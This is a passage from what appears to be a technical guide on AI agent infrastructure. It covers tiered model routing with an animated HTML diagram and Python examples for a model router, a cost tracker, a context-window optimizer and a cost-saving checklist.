    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1000px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 960px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="2" data-step-current="2" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Model Routing (Tiered Intelligence)</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 960 392" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-6-6-title 10-agent-infrastructure-6-6-desc">
        <title id="10-agent-infrastructure-6-6-title">Model Routing (Tiered Intelligence)</title>
        <desc id="10-agent-infrastructure-6-6-desc">Architecture diagram for Model Routing (Tiered Intelligence) illustrating relationships across User Request, Request Classifier (Small model or heuristic), Haiku, Sonnet and 2 related components.</desc>
        <defs>
          <pattern id="10-agent-infrastructure-6-6-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-6-6-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-6-6-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-6-6-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-6-6-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-6-6-dots)" opacity="0.55"/>
        <path class="dd-line-muted" d="M 192,112 V 124 Q 192,132 200,132 H 340 Q 348,132 348,140 V 232" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-6-6-arrow)"/>
        <path class="dd-line-accent" d="M 384,112 V 140 Q 384,148 392,148 H 531 Q 539,148 539,156 V 224" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-6-6-arrow-accent)"/>
        <path class="dd-line-muted" d="M 576,112 V 156 Q 576,164 584,164 H 584 Q 592,164 592,172 V 224" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-6-6-arrow)"/>
        <path class="dd-line-muted" d="M 768,112 V 172 Q 768,180 760,180 H 653 Q 645,180 645,188 V 224" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-6-6-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 384,112 V 140 Q 384,148 392,148 H 531 Q 539,148 539,156 V 224"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: User Request, Haiku, Sonnet">
          <rect class="dd-mask" x="116" y="48" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="116" y="48" width="152" height="64" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="124" y="54" width="32" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="140" y="63" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">USER</text>
          <text class="dd-txt-ink" x="192" y="91" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">User Request</text>
          <rect class="dd-mask" x="308" y="48" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="308" y="48" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="316" y="54" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="330" y="63" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="384" y="91" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Haiku</text>
          <rect class="dd-mask" x="500" y="48" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="500" y="48" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="508" y="54" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="522" y="63" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="576" y="91" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Sonnet</text>
          <rect class="dd-mask" x="692" y="48" width="152" height="64" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="692" y="48" width="152" height="64" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="700" y="54" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="714" y="63" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">SVC</text>
          <text class="dd-txt-ink" x="768" y="91" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Opus</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: Request Classifier, Blended Cost">
          <rect class="dd-mask" x="256" y="232" width="184" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-input" x="256" y="232" width="184" height="68" rx="6" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
          <rect class="dd-tag-soft" x="264" y="238" width="28" height="12" rx="2" fill="transparent" stroke="rgba(90,101,128,0.40)" stroke-width="0.8"/>
          <text class="dd-txt-soft" x="278" y="247" fill="#5a6580" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="348" y="269" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Request Classifier</text>
          <text class="dd-txt-muted" x="348" y="287" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(Small model or heuristic)</text>
          <rect class="dd-mask" x="480" y="224" width="224" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="480" y="224" width="224" height="84" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="488" y="230" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="504" y="239" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">CORE</text>
          <text class="dd-txt-ink" x="592" y="263" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Blended Cost</text>
          <text class="dd-txt-muted" x="592" y="281" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">~60% cheaper than routing 100% to</text>
          <text class="dd-txt-muted" x="592" y="294" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Opus</text>
          <text class="dd-wm-accent" x="696" y="302" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <line class="dd-rule" x1="40" y1="340" x2="920" y2="340" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="356" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-input" x="40" y="368" width="14" height="10" rx="2" fill="rgba(79,93,117,0.10)" stroke="#5a6580" stroke-width="1"/>
        <text class="dd-txt-muted" x="60" y="376" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Input / actor</text>
        <rect class="dd-box-backend" x="150" y="368" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="170" y="376" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
        <rect class="dd-box-focal" x="265" y="368" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="285" y="376" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>2</span> of 2</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

```python
from dataclasses import dataclass
from enum import Enum


class ModelTier(str, Enum):
    FAST = "fast"       # Haiku -- cheap, fast
    BALANCED = "balanced"  # Sonnet -- good balance
    POWERFUL = "powerful"  # Opus -- maximum capability


@dataclass(frozen=True)
class ModelConfig:
    model_id: str
    input_cost_per_million: float
    output_cost_per_million: float
    max_tokens: int
    tier: ModelTier


MODEL_CONFIGS = {
    ModelTier.FAST: ModelConfig(
        model_id="claude-haiku-4-20250414",
        input_cost_per_million=0.25,
        output_cost_per_million=1.25,
        max_tokens=8192,
        tier=ModelTier.FAST,
    ),
    ModelTier.BALANCED: ModelConfig(
        model_id="claude-sonnet-4-20250514",
        input_cost_per_million=3.0,
        output_cost_per_million=15.0,
        max_tokens=16384,
        tier=ModelTier.BALANCED,
    ),
    ModelTier.POWERFUL: ModelConfig(
        model_id="claude-opus-4-20250514",
        input_cost_per_million=15.0,
        output_cost_per_million=75.0,
        max_tokens=32768,
        tier=ModelTier.POWERFUL,
    ),
}


class ModelRouter:
    """Routes requests to the appropriate model tier based on complexity."""

    def __init__(self):
        self.classifier = self._build_classifier()

    def select_model(self, request: str, context: dict) -> ModelConfig:
        complexity = self._assess_complexity(request, context)
        return MODEL_CONFIGS[complexity]

    def _assess_complexity(self, request: str, context: dict) -> ModelTier:
        signals = {
            "token_count": len(request.split()),
            "has_code": any(
                kw in request.lower()
                for kw in ["code", "implement", "debug", "refactor"]
            ),
            "needs_reasoning": any(
                kw in request.lower()
                for kw in ["analyze", "compare", "design", "architect", "why"]
            ),
            "is_simple": any(
                kw in request.lower()
                for kw in ["summarize", "translate", "format", "list"]
            ),
            "tool_count": context.get("available_tools", 0),
            "conversation_length": context.get("message_count", 0),
        }

        # Simple heuristic routing -- production systems use a trained classifier
        if signals["is_simple"] and not signals["needs_reasoning"]:
            return ModelTier.FAST

        if signals["needs_reasoning"] and signals["tool_count"] > 5:
            return ModelTier.POWERFUL

        return ModelTier.BALANCED

    def _build_classifier(self):
        """
        Production systems train a small classifier on labeled data:
        (request_features) -> model_tier

        Training data comes from:
        1. A/B tests comparing model performance per tier
        2. Human quality ratings
        3. Task success/failure rates by model
        """
        pass


class CostTracker:
    """Tracks and reports agent costs in real time."""

    def __init__(self, budget_limit_usd: float = 100.0):
        self.budget_limit = budget_limit_usd
        self.total_cost = 0.0
        self.costs_by_model: dict[str, float] = {}
        self.costs_by_user: dict[str, float] = {}

    def record_usage(
        self,
        model: ModelConfig,
        input_tokens: int,
        output_tokens: int,
        user_id: str,
    ) -> dict:
        cost = (
            (input_tokens * model.input_cost_per_million / 1_000_000) +
            (output_tokens * model.output_cost_per_million / 1_000_000)
        )

        self.total_cost += cost
        self.costs_by_model[model.model_id] = (
            self.costs_by_model.get(model.model_id, 0) + cost
        )
        self.costs_by_user[user_id] = (
            self.costs_by_user.get(user_id, 0) + cost
        )

        if self.total_cost > self.budget_limit:
            raise BudgetExceededError(
                f"Budget limit ${self.budget_limit} exceeded. "
                f"Total cost: ${self.total_cost:.2f}"
            )

        return {
            "cost_usd": cost,
            "total_cost_usd": self.total_cost,
            "budget_remaining_usd": self.budget_limit - self.total_cost,
        }
```

### Prompt Optimization for Cost

```python
# Context window management to reduce token costs

class ContextOptimizer:
    """Reduces token usage by managing what goes into the context window."""

    def __init__(self, max_context_tokens: int = 100_000):
        self.max_tokens = max_context_tokens

    def optimize_messages(
        self, messages: list[dict], system_prompt: str
    ) -> list[dict]:
        """
        Strategies applied in order:
        1. Summarize old messages
        2. Remove redundant tool results
        3. Truncate large tool outputs
        4. Drop system prompt examples if context is tight
        """
        optimized = list(messages)  # Don't mutate original

        total_tokens = self._estimate_tokens(optimized) + len(system_prompt) // 4

        if total_tokens > self.max_tokens * 0.8:
            optimized = self._summarize_old_messages(optimized)

        if total_tokens > self.max_tokens * 0.8:
            optimized = self._truncate_tool_results(optimized)

        return optimized

    def _summarize_old_messages(
        self, messages: list[dict]
    ) -> list[dict]:
        """Keep last N messages verbatim, summarize earlier ones."""
        if len(messages) <= 6:
            return messages

        keep_recent = 6
        old_messages = messages[:-keep_recent]
        recent_messages = messages[-keep_recent:]

        summary = self._generate_summary(old_messages)

        return [
            {
                "role": "user",
                "content": f"[Previous conversation summary: {summary}]"
            },
            *recent_messages,
        ]

    def _truncate_tool_results(
        self, messages: list[dict], max_result_tokens: int = 2000
    ) -> list[dict]:
        """Truncate large tool results to save tokens."""
        result = []
        for msg in messages:
            if isinstance(msg.get("content"), list):
                new_content = []
                for block in msg["content"]:
                    if (
                        block.get("type") == "tool_result"
                        and len(str(block.get("content", ""))) > max_result_tokens * 4
                    ):
                        truncated_block = {
                            **block,
                            "content": str(block["content"])[:max_result_tokens * 4]
                            + "\n... [truncated]",
                        }
                        new_content.append(truncated_block)
                    else:
                        new_content.append(block)
                result.append({**msg, "content": new_content})
            else:
                result.append(msg)
        return result

    def _estimate_tokens(self, messages: list[dict]) -> int:
        return sum(len(str(m)) for m in messages) // 4

    def _generate_summary(self, messages: list[dict]) -> str:
        # In production, use a fast model to generate this summary
        return "Previous messages summarized for context efficiency."
```

### Cost Optimization Checklist

```
+---------------------------------------------------+--------+
| Technique                                         | Saving |
+---------------------------------------------------+--------+
| Model routing (use Haiku for 60% of requests)     | 40-60% |
| Semantic caching of repeated queries              | 20-40% |
| Context window summarization                      | 10-30% |
| Prompt optimization (shorter system prompts)      | 5-15%  |
| Tool result truncation                            | 5-10%  |
| Batching multiple user messages                   | 5-10%  |
| Early termination (stop unnecessary loops)        | 10-20% |
| Max iteration limits on agent loops               | 5-15%  |
+---------------------------------------------------+--------+
```

---

## 4. Latency Optimization

### Where Time Goes in an Agent Request

```html preview title="Where Time Goes in an Agent Request"
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Where Time Goes in an Agent Request</title>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Geist:wght@400;500;600&family=Geist+Mono:wght@400;500;600&family=Noto+Serif:ital@0;1&family=Noto+Sans+KR:wght@400;500;600&family=Noto+Serif+KR:wght@400&family=Noto+Sans+TC:wght@400;500;600&family=Noto+Serif+TC:wght@400&display=swap" rel="stylesheet">
  <style>
    *, *::before, *::after { box-sizing: border-box; }
    :root {
      color-scheme: light;
      --color-paper: #f5f5f5;
      --color-paper-2: #ececec;
      --color-card: #ffffff;
      --color-ink: #2d3142;
      --color-muted: #4f5d75;
      --color-soft: #5a6580;
      --color-rule: rgba(45,49,66,0.12);
      --color-rule-solid: #bfc0c0;
      --color-accent: #bf4520;
      --color-accent-tint: rgba(191,69,32,0.08);
      --color-link: #2e5aa8;
      --font-sans: 'Geist', system-ui, sans-serif;
      --font-sans-cjk: 'Geist', 'PingFang SC', 'Noto Sans SC', 'Noto Sans TC', 'Microsoft YaHei', sans-serif;
      --font-serif: 'Instrument Serif', 'Noto Serif', 'Noto Serif KR', 'Noto Serif TC', 'PingFang SC', serif;
      --font-mono: 'Geist Mono', ui-monospace, monospace;
      --motion-fast: 160ms;
      --motion-step: 420ms;
      --motion-hold: 560ms;
      --motion-total: 2800ms;
      --motion-ease: cubic-bezier(.2,.8,.2,1);
    }
    :root[data-theme="dark"] {
      color-scheme: dark;
      --color-paper: #2d3142;
      --color-paper-2: #393e53;
      --color-card: #393e53;
      --color-ink: #f5f5f5;
      --color-muted: #bfc0c0;
      --color-soft: #949eb2;
      --color-rule: rgba(245,245,245,0.12);
      --color-rule-solid: rgba(191,192,192,0.25);
      --color-accent: #f08a59;
      --color-accent-tint: rgba(240,138,89,0.12);
      --color-link: #739fdf;
    }
    @media (prefers-color-scheme: dark) {
      :root:not([data-theme="light"]) {
        color-scheme: dark;
        --color-paper: #2d3142;
        --color-paper-2: #393e53;
        --color-card: #393e53;
        --color-ink: #f5f5f5;
        --color-muted: #bfc0c0;
        --color-soft: #949eb2;
        --color-rule: rgba(245,245,245,0.12);
        --color-rule-solid: rgba(191,192,192,0.25);
        --color-accent: #f08a59;
        --color-accent-tint: rgba(240,138,89,0.12);
        --color-link: #739fdf;
      }
    }
    :root[data-theme="dark"] .dd-bg,
    :root[data-theme="dark"] .dd-mask { fill: #2d3142; }
    :root[data-theme="dark"] .dd-dot { fill: rgba(245,245,245,0.10); }
